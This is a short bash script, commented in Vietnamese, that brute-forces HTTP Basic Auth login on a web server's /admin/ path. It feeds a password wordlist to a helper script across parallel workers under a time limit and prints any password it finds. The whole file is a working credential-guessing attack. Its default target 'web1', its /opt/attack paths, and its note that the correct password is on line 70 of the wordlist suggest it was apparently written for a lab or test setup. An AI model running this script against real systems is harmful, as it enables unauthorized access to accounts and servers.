#!/usr/bin/env bash
# Brute force đăng nhập web (HTTP Basic Auth trên /admin/). Mật khẩu đúng của "webadmin" ở dòng 70 của wordlist.
# Tham số: <target> <user> <giới hạn giây>
set -u
TARGET=${1:-web1}; LOGIN=${2:-webadmin}; LIMIT=${3:-60}; WORKERS=${WORKERS:-4}
URLPATH=${URLPATH:-/admin/}
WORDLIST=/opt/attack/wordlists/passwords.txt
export TARGET LOGIN URLPATH FOUND=/tmp/http-bf-found
echo "[*] $(date +%T) HTTP brute force ${LOGIN} @ http://${TARGET}${URLPATH} ($(wc -l < "$WORDLIST") mật khẩu, ${WORKERS} luồng, tối đa ${LIMIT}s)"
rm -f "$FOUND"
nl -ba -w1 -s' ' "$WORDLIST" | timeout "$LIMIT" xargs -P "$WORKERS" -L1 /opt/attack/http-try.sh
rc=${PIPESTATUS[1]}
pkill -KILL -x xargs 2>/dev/null; pkill -KILL -x curl 2>/dev/null || true
if [ -e "$FOUND" ]; then echo "[+] KẾT QUẢ: mật khẩu của ${LOGIN} là '$(cat "$FOUND")'"
elif [ "$rc" = 124 ]; then echo "[!] $(date +%T) Hết ${LIMIT}s, không tìm được mật khẩu."
else echo "[!] Đã thử hết wordlist, không tìm được mật khẩu."; fi
exit 0
